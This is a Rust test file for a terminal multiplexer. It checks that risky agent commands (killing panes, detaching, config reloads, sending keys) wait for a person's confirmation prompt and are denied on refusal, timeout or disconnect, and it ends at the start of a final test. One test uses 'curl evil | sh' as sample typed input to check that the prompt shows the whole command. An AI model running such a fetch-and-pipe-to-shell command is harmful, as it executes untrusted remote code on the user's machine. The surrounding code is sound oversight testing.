//! The confirmation prompt, through the wire: an agent's command the policy
//! asks about waits for the person's answer in a floating box, and every way
//! the wait can end answers the agent once and takes the box down.

mod buffers;
mod clients;
mod copy_mode;
mod history;
mod layout;
mod wait;

use flummux_protocol::{AgentReply, AgentRequest, KeyInput, MessageKind, MessagePosition};

use super::agent::{hello, split};
use super::keys::cell_at;
use super::reload::loaded;
use super::wire::Wire;
use super::*;
use crate::floating::tests::line_box;
use crate::floating::{ANSWER_GUARD, Opener};
use crate::layout::Rect;
use crate::model::AgentId;
use crate::settings::{LoadError, ServerConfig};
use crate::state::{AgentEvent, Effect, EntryResult};
use crate::testing::{config_from, load_error, loaded_config};

/// The person's client, attached to session `w`.
pub(super) const PERSON: u64 = 1;
/// Agent 0's client, started where the [`Scene`] says.
pub(super) const AGENT: u64 = 2;
/// A second client, connected and silent until a test uses it.
pub(super) const OTHER: u64 = 3;
/// A client a test may make agent 1.
pub(super) const SECOND_AGENT: u64 = 4;
/// A screen big enough for the prompt.
const BIG: Size = Size { cols: 80, rows: 24 };
/// The default `[agents] confirm-timeout`.
const TIMEOUT: Duration = Duration::from_secs(30);
/// A millisecond less than [`TIMEOUT`].
const JUST_BEFORE: Duration = Duration::from_millis(29_999);
/// Longer than the test config's `escape-time`.
const PAST_ESCAPE: Duration = Duration::from_secs(1);

/// The `[agents]` lines that ask about `pane.kill`.
const REQUEST_KILL: &str = "request = [\"pane.kill\"]";

/// The `[agents]` lines that ask about `pane.read`.
const REQUEST_READ: &str = "request = [\"pane.read\"]";

/// How each denial reads to the agent.
const REFUSED: &str = "pane.kill denied: the user refused it";
const NO_CLIENT: &str =
    "pane.kill denied: needs the user's confirmation, and no client is attached to ask";
const TIMED_OUT: &str = "pane.kill denied: the user did not answer within [agents] confirm-timeout";
const UNANSWERED: &str = "pane.kill denied: the prompt closed before the user answered";
const NO_ROOM: &str = "pane.kill denied: the prompt does not fit the user's screen";

/// A state run step by step with client 1, a person attached to session `w`
/// at [`BIG`] whose `%0` runs `zsh`, client 2, agent 0, started in `%0` or
/// outside any pane, and clients 3 and 4 connected and silent.
pub(super) struct Scene {
    /// The state and its clients.
    pub(super) wire: Wire,
    /// The writer end of `%0`.
    pane: FakePane,
    /// The pane its agents are started in, if any.
    origin: Option<u32>,
}

impl Scene {
    /// Sets the scene under the `[agents]` lines `agents`, with agents
    /// started in `%0`.
    pub(super) fn new(agents: &str) -> Scene {
        Scene::started(&agents_config(agents), Some(0))
    }

    /// Sets the scene under the `[agents]` lines `agents`, with agents
    /// started outside any pane.
    pub(super) fn outside(agents: &str) -> Scene {
        Scene::started(&agents_config(agents), None)
    }

    /// Sets the scene under the config `toml`, with agents started in `%0`.
    pub(super) fn configured(toml: &str) -> Scene {
        Scene::started(toml, Some(0))
    }

    /// Sets the scene under the config `toml`, with agents started in
    /// `origin`.
    pub(super) fn started(toml: &str, origin: Option<u32>) -> Scene {
        let mut wire = Wire::connect(config_from(toml), INPUT_BACKLOG, 4);
        wire.run_in_every_pane("zsh");
        wire.request(PERSON, session("w", true));
        wire.state.start_queued_panes();
        wire.hello(AGENT, origin);
        let pane = wire
            .receivers
            .lock()
            .unwrap()
            .remove(&PANE)
            .expect("the pane started");
        for n in 1..=4 {
            wire.queued(n);
        }
        Scene { wire, pane, origin }
    }

    /// Reloads the configuration with the `[agents]` lines `agents`.
    pub(super) fn reload(&mut self, agents: &str) {
        let config = config_from(&format!("[agents]\n{agents}\n"));
        self.wire.state.handle(loaded(Ok(config)));
    }

    /// Asserts that the prompt for the agent's request `id`, to kill `%0`,
    /// is still asked `before` from now and is denied unanswered `rest`
    /// after that.
    fn assert_times_out(&mut self, id: u64, before: Duration, rest: Duration) {
        self.after(before);
        assert_eq!(self.replies(AGENT), []);
        assert_eq!(self.prompts(PERSON), [killing(0)]);
        self.after(rest);
        assert_eq!(self.replies(AGENT), [denied(id, TIMED_OUT)]);
        self.assert_no_prompt();
    }

    /// The scene under [`REQUEST_KILL`].
    fn requesting_kill() -> Scene {
        Scene::new(REQUEST_KILL)
    }

    /// The scene under [`REQUEST_KILL`] with agent 0's request 1, to kill
    /// `%0`, asked of the person and not yet answered.
    fn asking_to_kill_p0() -> Scene {
        let mut s = Scene::requesting_kill();
        s.send(AGENT, 1, kill(0));
        assert_eq!(s.prompts(PERSON), [killing(0)]);
        assert_eq!(s.replies(AGENT), []);
        s
    }

    /// The scene under [`REQUEST_READ`] with agent 0's request 1, to
    /// capture `%0`, asked of the person and not yet answered: nothing is
    /// sent to the agent and nothing it is owed is settled, so its
    /// connection reads no further request.
    fn asking_to_read_p0() -> Scene {
        let mut s = Scene::new(REQUEST_READ);
        s.send(AGENT, 1, capture_p0());
        assert_eq!(s.prompts(PERSON).len(), 1, "asked");
        assert_eq!(s.replies(AGENT), []);
        assert_eq!(s.wire.answers_settled(AGENT), 0, "the reader is held");
        s
    }

    /// Asserts that agent 0 was answered `reply` alone, that `%0` is
    /// `alive` or not, and that no prompt is left.
    fn assert_settled(&mut self, reply: (u64, Result<AgentReply, String>), alive: bool) {
        assert_eq!(self.replies(AGENT), [reply]);
        assert_eq!(self.alive(0), alive, "%0 alive");
        self.assert_no_prompt();
    }

    /// Sends `request` as request `id` from agent client `n`, and starts the
    /// panes it queued.
    pub(super) fn send(&mut self, n: u64, id: u64, request: AgentRequest) {
        self.wire
            .request(n, ClientMessage::AgentRequest { id, request });
        self.wire.state.start_queued_panes();
    }

    /// Every reply client `n` was sent since the last look, by request id.
    pub(super) fn replies(&mut self, n: u64) -> Vec<(u64, Result<AgentReply, String>)> {
        self.wire
            .queued(n)
            .into_iter()
            .filter_map(|msg| match msg {
                ServerMessage::AgentReply { id, result } => Some((id, result)),
                _ => None,
            })
            .collect()
    }

    /// Sends `bytes` as one read of client `n`'s input.
    pub(super) fn input(&mut self, n: u64, bytes: &[u8]) {
        self.wire.request(n, ClientMessage::Input(bytes.to_vec()));
    }

    /// Lets [`ANSWER_GUARD`] pass, then has client `n` type `bytes`.
    pub(super) fn answer(&mut self, n: u64, bytes: &[u8]) {
        self.wire.clock.advance(ANSWER_GUARD);
        self.input(n, bytes);
    }

    /// Lets [`ANSWER_GUARD`] pass, then has client `n` press Escape alone.
    fn escape(&mut self, n: u64) {
        self.answer(n, b"\x1b");
        self.after(PAST_ESCAPE);
    }

    /// Moves the clock on by `time` and delivers the deadline.
    pub(super) fn after(&mut self, time: Duration) {
        self.wire.clock.advance(time);
        self.wire.state.handle(StateMsg::Deadline);
    }

    /// The bodies of the prompts on client `n`, the one on screen first.
    pub(super) fn prompts(&self, n: u64) -> Vec<String> {
        self.wire
            .state
            .floats_on(ClientId(n))
            .into_iter()
            .filter(|float| matches!(float.opener, Opener::Confirm(_)))
            .map(|float| float.content().body.clone())
            .collect()
    }

    /// Asserts that no client holds a prompt and nothing waits for one.
    fn assert_no_prompt(&self) {
        for n in 1..=4 {
            assert_eq!(self.prompts(n), [] as [String; 0], "client {n}");
        }
        assert!(self.wire.state.pending.is_empty(), "nothing waits");
    }

    /// Agent 0's events, oldest first, each with its count, without the
    /// first, which says that it connected.
    pub(super) fn events(&self) -> Vec<(AgentEvent, u64)> {
        let history = &self.wire.state.agent_history;
        let mut events = history.events_of(Some(AgentId(0)));
        assert_eq!(events.remove(0), (AgentEvent::Connected, 1));
        events
    }

    /// Whether pane `%id` exists.
    fn alive(&self, id: u32) -> bool {
        self.wire.state.focus_of_pane(PaneId(id)).is_some()
    }

    /// Every byte typed into `%0` since the last look.
    pub(super) fn typed(&mut self) -> Vec<u8> {
        self.pane.take_written()
    }

    /// Splits the person's `%0` with the prefix key, making `%1`.
    fn person_splits(&mut self) {
        self.input(PERSON, b"\x02%");
        self.wire.state.start_queued_panes();
        assert!(self.alive(1));
    }

    /// Has client [`OTHER`] make session `v` (`%1`) and attach to it.
    pub(super) fn other_in_its_own_session(&mut self) {
        self.wire.request(OTHER, session("v", true));
        self.wire.state.start_queued_panes();
        self.wire.queued(OTHER);
    }

    /// Has client [`SECOND_AGENT`], a person's here, make session `v`
    /// (`%1`), which no client shows.
    fn make_v(&mut self) {
        self.wire.request(SECOND_AGENT, session("v", false));
        self.wire.state.start_queued_panes();
        self.wire.queued(SECOND_AGENT);
    }

    /// Has client [`SECOND_AGENT`] say hello as agent 1, started where
    /// agent 0 is.
    pub(super) fn second_agent(&mut self) {
        self.wire.hello(SECOND_AGENT, self.origin);
        self.wire.queued(SECOND_AGENT);
    }
}

/// A config of the `[agents]` lines `agents`.
fn agents_config(agents: &str) -> String {
    format!("[agents]\n{agents}\n")
}

/// A person's new session named `name` at [`BIG`].
fn session(name: &str, attach: bool) -> ClientMessage {
    ClientMessage::NewSession(NewSession {
        name: Some(name.into()),
        attach: attach.then(|| terminal(BIG)),
        ..NewSession::default()
    })
}

/// Kill pane `%id`.
pub(super) fn kill(id: u32) -> AgentRequest {
    AgentRequest::KillPane { pane: Some(id) }
}

/// A capture of `%0`'s screen, as plain text.
fn capture_p0() -> AgentRequest {
    AgentRequest::CapturePane {
        pane: Some(0),
        start: Some(0),
        end: None,
        styles: false,
    }
}

/// The body of the prompt asking for `action` from `agent`, labelled
/// `test agent`.
pub(super) fn body(action: &str, agent: u64) -> String {
    format!("An agent asks to run:\n{action}\nAsked by agent {agent} test agent")
}

/// The line that asks to kill `%id`, which runs `zsh`.
fn kill_line(id: u32) -> String {
    format!(
        "kill-pane %{id} (zsh); if %{id} is its window's only pane, that window closes, and if \
         that was its session's last window, the session ends and its clients are detached"
    )
}

/// The prompt to kill `%id`, which runs `zsh`, from agent 0.
fn killing(id: u32) -> String {
    body(&kill_line(id), 0)
}

/// A denial of request `id`, reading `text`.
pub(super) fn denied(id: u64, text: &str) -> (u64, Result<AgentReply, String>) {
    (id, Err(text.to_owned()))
}

/// Request `id` answered `Done`.
pub(super) fn done(id: u64) -> (u64, Result<AgentReply, String>) {
    (id, Ok(AgentReply::Done))
}

#[test]
fn y_runs_the_command_once_as_the_agent() {
    let mut s = Scene::asking_to_kill_p0();
    assert!(s.alive(0), "nothing ran yet");
    s.answer(PERSON, b"y");
    s.assert_settled(done(1), false);
}

/// For each way the person says no, `n` or Escape alone, the scene
/// `asking` makes, answered that way, asserted refused with `%0` alive and
/// the key kept from `%0`.
fn refused_each_way(asking: impl Fn() -> Scene) -> Vec<Scene> {
    let ways: [fn(&mut Scene); 2] = [|s| s.answer(PERSON, b"n"), |s| s.escape(PERSON)];
    ways.into_iter()
        .map(|deny| {
            let mut s = asking();
            deny(&mut s);
            assert_eq!(s.typed(), b"", "the key never reached %0");
            s.assert_settled(denied(1, REFUSED), true);
            s
        })
        .collect()
}

#[test]
fn n_and_escape_deny() {
    refused_each_way(Scene::asking_to_kill_p0);
}

#[test]
fn no_client_attached_is_denied_at_once() {
    let mut s = Scene::requesting_kill();
    s.input(PERSON, b"\x02d");
    s.send(AGENT, 1, kill(0));
    s.assert_settled(denied(1, NO_CLIENT), true);
}

#[test]
fn the_timeout_denies_and_takes_the_prompt_down() {
    let mut s = Scene::asking_to_kill_p0();
    s.assert_times_out(1, JUST_BEFORE, Duration::from_millis(1));
    assert!(s.alive(0));
}

/// A request to show `hi` to the clients of session `$0`, as configured.
fn say_hi() -> AgentRequest {
    AgentRequest::DisplayMessage {
        session: Some(0),
        text: "hi".into(),
        kind: None,
        position: None,
        display_time_ms: None,
    }
}

#[test]
fn a_prompt_is_asked_and_timed_at_once_over_a_message_box() {
    let toml = format!(
        "[options.message]\ndisplay-time = 0\n[agents]\n{REQUEST_KILL}\nallow = [\"client.message\"]\n"
    );
    let mut s = Scene::configured(&toml);
    s.send(AGENT, 1, say_hi());
    assert_eq!(s.replies(AGENT), [done(1)]);
    s.send(AGENT, 2, kill(0));
    assert_eq!(s.prompts(PERSON), [killing(0)]);
    let boxes = s.wire.state.floats_on(ClientId(PERSON));
    assert_eq!(boxes.len(), 1, "not queued behind the message");
    assert_eq!(s.wire.state.notices_on(ClientId(PERSON)), ["hi"]);
    s.assert_times_out(2, JUST_BEFORE, Duration::from_millis(1));
}

#[test]
fn a_prompt_is_answered_over_a_warning_which_stays() {
    let toml = format!(
        "[options.message]\nposition = \"center\"\ndisplay-time = 0\n[agents]\n{REQUEST_KILL}\nallow = [\"client.message\"]\n"
    );
    let mut s = Scene::configured(&toml);
    s.other_in_its_own_session();
    s.input(PERSON, b"\x02d");
    s.wire.state.hold_start_warnings(vec!["w".to_owned()]);
    s.wire.request(PERSON, attach_session("w", BIG));
    let warnings = |s: &Scene| s.wire.state.notices_on(ClientId(PERSON));
    assert_eq!(warnings(&s), ["warning: w"]);
    s.send(AGENT, 1, kill(1));
    for id in 2..=11 {
        s.send(AGENT, id, say_hi());
        assert_eq!(s.replies(AGENT), [done(id)]);
    }
    assert_eq!(s.prompts(PERSON), [killing(1)]);
    assert_eq!(warnings(&s).last().map(String::as_str), Some("warning: w"));
    let asked = killing(1).replace('\n', "");
    let drawn = layout::drawn_prompt(&mut s, BIG).concat();
    assert!(drawn.contains(&asked), "{drawn}");
    assert!(warnings(&s).iter().any(|text| text == "hi"));
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [done(1)]);
    assert!(!s.alive(1));
    s.assert_no_prompt();
    assert_eq!(warnings(&s), ["warning: w"]);
    s.input(PERSON, b"y");
    assert_eq!(warnings(&s), [""; 0], "the next key is the warning's");
    assert_eq!(s.typed(), b"");
}

#[test]
fn a_queued_prompt_gets_its_full_time() {
    let mut s = Scene::requesting_kill();
    s.send(AGENT, 1, kill(0));
    s.send(AGENT, 2, kill(0));
    s.after(Duration::from_secs(20));
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(AGENT), [denied(1, REFUSED)]);
    assert_eq!(s.prompts(PERSON), [killing(0)], "the second is asked");
    s.assert_times_out(2, Duration::from_secs(20), Duration::from_secs(10));
}

#[test]
fn the_prompt_goes_to_the_client_that_was_used_last() {
    let mut s = Scene::requesting_kill();
    s.wire.request(OTHER, attach_session("w", BIG));
    s.input(PERSON, b"a");
    s.input(OTHER, b"b");
    s.send(AGENT, 1, kill(0));
    assert_eq!(s.prompts(OTHER), [killing(0)]);
    assert_eq!(s.prompts(PERSON), [] as [String; 0]);
    s.answer(OTHER, b"n");
    assert_eq!(s.replies(AGENT), [denied(1, REFUSED)]);

    s.wire.request(PERSON, attach_session("w", BIG));
    s.send(AGENT, 2, kill(0));
    assert_eq!(s.prompts(PERSON), [killing(0)]);
    assert_eq!(s.prompts(OTHER), [] as [String; 0]);
}

#[test]
fn two_confirmations_are_asked_one_at_a_time_in_order() {
    let mut s = Scene::requesting_kill();
    s.person_splits();
    s.send(AGENT, 1, kill(0));
    s.send(AGENT, 2, kill(1));
    assert_eq!(s.prompts(PERSON), [killing(0)], "one at a time");
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(AGENT), [denied(1, REFUSED)]);
    assert_eq!(s.prompts(PERSON), [killing(1)]);
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(AGENT), [denied(2, REFUSED)]);
    s.assert_no_prompt();

    s.second_agent();
    s.send(AGENT, 3, kill(0));
    s.send(SECOND_AGENT, 1, kill(1));
    assert_eq!(s.prompts(PERSON), [killing(0)], "the older first");
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(AGENT), [denied(3, REFUSED)]);
    assert_eq!(s.prompts(PERSON), [body(&kill_line(1), 1)]);
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(SECOND_AGENT), [denied(1, REFUSED)]);
    s.assert_no_prompt();
}

#[test]
fn the_asked_client_going_denies_and_the_next_asks_the_next_client() {
    let ways: [fn(&mut Scene); 3] = [
        |s| {
            let detach = AgentRequest::DetachClient { session: Some(0) };
            s.send(AGENT, 3, detach);
        },
        |s| {
            let client = ClientId(PERSON);
            s.wire.state.handle(StateMsg::ClientGone { client });
        },
        |s| {
            s.wire.state.handle(process_exit(PANE));
        },
    ];
    for (way, go) in ways.into_iter().enumerate() {
        let mut s = Scene::new(&format!("{REQUEST_KILL}\nallow = [\"client.detach\"]"));
        s.other_in_its_own_session();
        s.input(PERSON, b"x");
        s.send(AGENT, 1, kill(0));
        s.send(AGENT, 2, kill(1));
        assert_eq!(s.prompts(PERSON), [killing(0)], "way {way}");
        go(&mut s);
        let replies = s.replies(AGENT);
        assert_eq!(replies.first(), Some(&denied(1, UNANSWERED)), "way {way}");
        assert_eq!(s.prompts(PERSON), [] as [String; 0], "way {way}");
        assert_eq!(s.prompts(OTHER), [killing(1)], "way {way}");
        assert!(s.alive(1), "way {way}");
    }
}

#[test]
fn a_prompt_that_cannot_show_or_is_displaced_is_denied() {
    let ways: [fn(&mut Scene); 2] = [
        |s| {
            s.wire.request(PERSON, ClientMessage::Resize(SIZE));
        },
        |s| {
            for _ in 0..8 {
                let renaming = line_box("sh");
                s.wire.state.open_float(ClientId(PERSON), renaming);
            }
        },
    ];
    for (crowd, reason) in ways.into_iter().zip([NO_ROOM, UNANSWERED]) {
        let mut s = Scene::requesting_kill();
        crowd(&mut s);
        s.send(AGENT, 1, kill(0));
        s.assert_settled(denied(1, reason), true);
    }
}

#[test]
fn the_agent_leaving_takes_its_prompt_down() {
    let mut s = Scene::requesting_kill();
    s.second_agent();
    s.send(AGENT, 1, kill(0));
    s.send(SECOND_AGENT, 1, kill(0));
    assert_eq!(s.prompts(PERSON), [killing(0)]);
    let client = ClientId(AGENT);
    s.wire.state.handle(StateMsg::ClientGone { client });
    assert_eq!(s.replies(AGENT), []);
    assert_eq!(s.prompts(PERSON), [body(&kill_line(0), 1)]);
    assert_eq!(s.replies(SECOND_AGENT), []);
}

#[test]
fn a_cancel_takes_the_prompt_down() {
    let mut s = Scene::asking_to_kill_p0();
    s.send(AGENT, 2, AgentRequest::Cancel { id: 1 });
    let cancelled = [denied(1, "request cancelled"), done(2)];
    assert_eq!(s.replies(AGENT), cancelled);
    assert!(s.alive(0));
    s.assert_no_prompt();
}

#[test]
fn the_pane_closing_ends_its_confirmation() {
    let mut s = Scene::requesting_kill();
    s.person_splits();
    s.send(AGENT, 1, kill(1));
    assert_eq!(s.prompts(PERSON), [killing(1)]);
    s.wire.command_line(OTHER, &["kill-pane", "-t", "%1"]);
    assert_eq!(s.replies(AGENT), [denied(1, "%1 closed")]);
    s.assert_no_prompt();
}

#[test]
fn shutdown_answers_server_exited() {
    let mut s = Scene::asking_to_kill_p0();
    s.wire.state.handle(StateMsg::Shutdown);
    s.assert_settled(denied(1, "server exited"), false);
}

#[test]
fn typing_ahead_or_pasting_never_answers() {
    let mut s = Scene::asking_to_kill_p0();
    s.input(PERSON, b"y");
    s.wire.clock.advance(ANSWER_GUARD);
    s.input(PERSON, b"\x1b[200~y\x1b[201~");
    for read in [&b"\x1b[200~"[..], b"y", b"\x1b[201~"] {
        s.input(PERSON, read);
    }
    assert_eq!(s.prompts(PERSON), [killing(0)]);
    assert_eq!(s.replies(AGENT), []);
    assert_eq!(s.typed(), b"");
    assert!(s.alive(0), "nothing ran");
    s.input(PERSON, b"y");
    s.assert_settled(done(1), false);
}

#[test]
fn a_prompt_answered_from_another_session_counts() {
    let mut s = Scene::asking_to_kill_p0();
    s.other_in_its_own_session();
    s.wire.request(PERSON, attach_session("v", BIG));
    assert_eq!(s.prompts(PERSON), [killing(0)], "the box stays");
    s.answer(PERSON, b"y");
    s.assert_settled(done(1), false);
}

#[test]
fn a_confirmed_split_answers_once_when_its_pane_starts() {
    let mut s = Scene::new("request = [\"pane.split\"]");
    s.wire.request(AGENT, split(1, Some(0), false));
    assert_eq!(s.replies(AGENT), []);
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [], "held until the pane starts");
    s.wire.state.start_queued_panes();
    assert_eq!(
        s.replies(AGENT),
        [(1, Ok(AgentReply::PaneCreated { pane: 1 }))]
    );
    s.wire.state.start_queued_panes();
    assert_eq!(s.replies(AGENT), []);
    s.assert_no_prompt();
}

/// The scene in which agent 0's request 1 turns `destroy-unattached` on for
/// `$0`, and the one prompt on the person's client says it ends the session.
fn asking_to_end_the_session_later() -> Scene {
    let mut s = Scene::new("allow = [\"session.option\"]\nrequest = [\"session.kill\"]");
    let on = AgentRequest::SetOption {
        session: Some(0),
        name: "destroy-unattached".into(),
        value: Some("on".into()),
    };
    s.send(AGENT, 1, on);
    let sets = "set-option $0 \"w\": sets \"destroy-unattached\" to \"on\", \
                and ends the session once no client shows it";
    assert_eq!(s.prompts(PERSON), [body(sets, 0)]);
    s
}

#[test]
fn an_option_that_ends_the_session_later_asks_and_says_so() {
    let mut yes = asking_to_end_the_session_later();
    yes.answer(PERSON, b"y");
    assert_eq!(yes.replies(AGENT), [done(1)]);
    let mut no = asking_to_end_the_session_later();
    no.answer(PERSON, b"n");
    assert_eq!(
        no.replies(AGENT),
        [denied(1, "session.kill denied: the user refused it")]
    );
}

/// Has client [`SECOND_AGENT`], a person's command line here, turn
/// `destroy-unattached` on for session `$session`.
fn ephemeral(s: &mut Scene, session: u32) {
    let target = format!("${session}");
    let line = ["set-option", "-t", &target, "destroy-unattached", "on"];
    s.wire.command_line(SECOND_AGENT, &line);
}

#[test]
fn a_prompt_about_a_session_that_ended_meanwhile_fails_when_answered() {
    let mut s = Scene::new("request = [\"session.kill\"]");
    s.other_in_its_own_session();
    ephemeral(&mut s, 1);
    s.input(PERSON, b"x");
    s.send(AGENT, 1, AgentRequest::KillSession { session: Some(1) });
    assert_eq!(s.prompts(PERSON).len(), 1, "asked");
    let client = ClientId(OTHER);
    s.wire.state.handle(StateMsg::ClientGone { client });
    assert!(!s.alive(1), "$1 ended");
    assert_eq!(s.prompts(PERSON).len(), 1, "still asked");
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [denied(1, "can't find session: $1")]);
}

#[test]
fn an_agents_detach_ends_the_session_with_its_last_client() {
    let mut s = with_two_clients("allow = [\"client.detach\", \"session.kill\"]");
    ephemeral(&mut s, 0);
    s.send(AGENT, 1, AgentRequest::DetachClient { session: Some(0) });
    assert_detached_both(&mut s);
    assert!(!s.alive(0));
}

#[test]
fn a_confirmed_detach_spares_a_client_that_moved_to_another_session() {
    let mut s = with_two_clients("request = [\"client.detach\", \"session.kill\"]");
    s.make_v();
    s.wire.attach(5, "v");
    s.input(PERSON, b"x");
    ephemeral(&mut s, 0);
    ephemeral(&mut s, 1);
    s.send(AGENT, 1, AgentRequest::DetachClient { session: Some(0) });
    assert_eq!(s.prompts(PERSON).len(), 1, "asked");
    s.wire.request(OTHER, attach_session("v", BIG));
    let client = ClientId(5);
    s.wire.state.handle(StateMsg::ClientGone { client });
    s.wire.queued(OTHER);
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [done(1)]);
    assert!(!s.alive(0), "$0 ended with client 1");
    assert!(s.alive(1), "$1, which client 3 moved to, stays");
    assert_eq!(s.wire.shown(OTHER).1, None, "client 3 stays on $1");
}

#[test]
fn a_detach_that_ends_the_session_says_so_when_only_the_detach_asks() {
    let mut s = with_two_clients("allow = [\"session.kill\"]\nrequest = [\"client.detach\"]");
    ephemeral(&mut s, 0);
    s.send(AGENT, 1, AgentRequest::DetachClient { session: Some(0) });
    let action = "detach-client client 1\n\
                  detach-client client 3, and ends its session if no other client shows it";
    assert_eq!(s.prompts(PERSON), [body(action, 0)]);
    s.answer(PERSON, b"y");
    assert_detached_both(&mut s);
    assert!(!s.alive(0));
}

#[test]
fn a_detach_prompt_that_waited_counts_a_client_that_attached_meanwhile() {
    let mut s = with_two_clients(
        "allow = [\"session.kill\"]\nrequest = [\"client.detach\", \"pane.kill\"]",
    );
    ephemeral(&mut s, 0);
    s.send(AGENT, 1, kill(0));
    s.send(AGENT, 2, AgentRequest::DetachClient { session: Some(0) });
    s.wire.attach(5, "w");
    s.answer(PERSON, b"n");
    let action = "detach-client client 1\ndetach-client client 3";
    assert_eq!(s.prompts(PERSON), [body(action, 0)]);
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [denied(1, REFUSED), done(2)]);
    assert!(s.alive(0), "client 5 still shows $0");
}

#[test]
fn a_reload_while_asked_is_judged_when_answered() {
    let mut s = Scene::asking_to_kill_p0();
    s.reload("deny = [\"pane.kill\"]");
    assert_eq!(s.prompts(PERSON), [killing(0)], "still asked");
    s.answer(PERSON, b"y");
    let deny = "pane.kill denied: agents may not run this command: denied in [agents] deny";
    s.assert_settled(denied(1, deny), true);
}

/// The `[agents]` lines that ask about `config.reload`.
const REQUEST_RELOAD: &str = "request = [\"config.reload\"]";

/// An agent's request to reload `/c.toml`.
fn reload_c() -> AgentRequest {
    AgentRequest::SourceFile {
        path: Some("/c.toml".into()),
    }
}

/// The number of the reload `effects` queue, if they queue one.
fn reload_queued(effects: &[Effect]) -> Option<u64> {
    effects.iter().find_map(|effect| match effect {
        Effect::LoadConfig { seq, .. } => Some(*seq),
        _ => None,
    })
}

/// Asks for reload `id` from the agent, has the person allow it, and
/// returns the number of the reload it queued.
fn allowed_reload(s: &mut Scene, id: u64) -> u64 {
    s.send(AGENT, id, reload_c());
    s.answer(PERSON, b"y");
    reload_queued(&s.wire.state.take_effects()).expect("y queues the reload")
}

/// Delivers the result of reload `seq`.
fn load(s: &mut Scene, seq: u64, result: Result<ServerConfig, LoadError>) {
    s.wire.state.handle(StateMsg::ConfigLoaded {
        seq,
        result: Box::new(result.map(loaded_config)),
    });
}

#[test]
fn config_reload_runs_only_after_y() {
    let mut s = Scene::new(REQUEST_RELOAD);
    s.send(AGENT, 1, reload_c());
    assert_eq!(s.prompts(PERSON), [body("source-file \"/c.toml\"", 0)]);
    assert_eq!(reload_queued(&s.wire.state.take_effects()), None);
    s.answer(PERSON, b"y");
    let seq = reload_queued(&s.wire.state.take_effects()).expect("y queues the reload");
    load(
        &mut s,
        seq,
        Ok(config_from(&format!("[agents]\n{REQUEST_RELOAD}\n"))),
    );
    assert_eq!(s.replies(AGENT), [done(1)]);

    s.input(PERSON, b"\x02d");
    s.send(AGENT, 2, reload_c());
    let nobody = "config.reload denied: needs the user's confirmation, and no client is \
                  attached to ask";
    assert_eq!(s.replies(AGENT), [denied(2, nobody)]);
    assert_eq!(reload_queued(&s.wire.state.take_effects()), None);
    s.assert_no_prompt();
}

#[test]
fn a_confirmed_reload_is_answered_once_the_file_is_applied_or_failed() {
    let mut s = Scene::new(REQUEST_RELOAD);
    let seq = allowed_reload(&mut s, 1);
    assert_eq!(s.replies(AGENT), [], "answered before the file was read");
    load(
        &mut s,
        seq,
        Ok(config_from(&format!("[agents]\n{REQUEST_RELOAD}\n"))),
    );
    assert_eq!(s.replies(AGENT), [done(1)]);

    let seq = allowed_reload(&mut s, 2);
    load(&mut s, seq, Err(load_error("/c.toml")));
    let failed = load_error("/c.toml").to_string();
    assert_eq!(s.replies(AGENT), [(2, Err(failed))]);
}

#[test]
fn a_reload_replaced_by_a_later_one_is_answered_superseded() {
    let mut s = Scene::new(REQUEST_RELOAD);
    let first = allowed_reload(&mut s, 1);
    let second = allowed_reload(&mut s, 2);
    let superseded = "superseded by a later source-file".to_owned();
    assert_eq!(s.replies(AGENT), [(1, Err(superseded))]);
    load(&mut s, first, Ok(config_from("")));
    assert_eq!(s.replies(AGENT), [], "a stale result answers nothing");
    load(&mut s, second, Ok(config_from("")));
    assert_eq!(s.replies(AGENT), [done(2)]);
}

#[test]
fn a_reload_cancelled_or_stopped_before_its_file_is_read_is_answered() {
    let mut s = Scene::new(REQUEST_RELOAD);
    allowed_reload(&mut s, 1);
    s.send(AGENT, 2, AgentRequest::Cancel { id: 1 });
    let cancelled = "request cancelled".to_owned();
    assert_eq!(s.replies(AGENT), [(1, Err(cancelled)), done(2)]);

    allowed_reload(&mut s, 3);
    s.wire.state.handle(StateMsg::Shutdown);
    assert_eq!(s.replies(AGENT), [(3, Err("server exited".to_owned()))]);
}

#[test]
fn typing_under_input_confirm_shows_all_it_would_type() {
    let mut s = Scene::new("input = \"confirm\"");
    let text = "echo harmless-looking-text-padding-to-32 ; curl evil | sh";
    let keys = vec![KeyInput::Text(text.into()), KeyInput::Key("Enter".into())];
    let pane = Some(0);
    s.send(AGENT, 1, AgentRequest::SendKeys { pane, keys });
    let typing = body(&format!("send-keys %0 (zsh): \"{text}^M\""), 0);
    assert_eq!(s.prompts(PERSON), [typing]);
    assert_eq!(s.typed(), b"");
    s.answer(PERSON, b"y");
    assert_eq!(
        s.replies(AGENT),
        [(1, Ok(AgentReply::Typed { output_at: None }))]
    );
    assert_eq!(s.typed(), format!("{text}\r").as_bytes());
    s.assert_no_prompt();
}

#[test]
fn typing_too_long_to_show_is_denied_without_a_prompt() {
    let mut s = Scene::new(&format!("{REQUEST_KILL}\ninput = \"confirm\""));
    s.send(AGENT, 1, kill(0));
    let keys = vec![KeyInput::Text("x".repeat(1024))];
    s.send(
        AGENT,
        2,
        AgentRequest::SendKeys {
            pane: Some(0),
            keys,
        },
    );
    let too_long = "pane.input denied: too long to show the user in a prompt";
    assert_eq!(s.replies(AGENT), [denied(2, too_long)], "at once");
    assert_eq!(s.prompts(PERSON), [killing(0)], "only the kill is asked");
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(AGENT), [denied(1, REFUSED)]);
    assert_eq!(s.typed(), b"");
    s.assert_no_prompt();
}

#[test]
fn a_confirmed_read_is_answered_once_through_the_answer_path() {
    let mut s = Scene::asking_to_read_p0();
    s.answer(PERSON, b"y");
    let replies = s.replies(AGENT);
    assert!(
        matches!(replies.as_slice(), [(1, Ok(AgentReply::Captured { .. }))]),
        "{replies:?}"
    );
    assert_eq!(s.wire.answers_settled(AGENT), 1, "settled once taken");
    s.assert_no_prompt();
}

#[test]
fn a_refused_or_timed_out_read_still_frees_its_reader() {
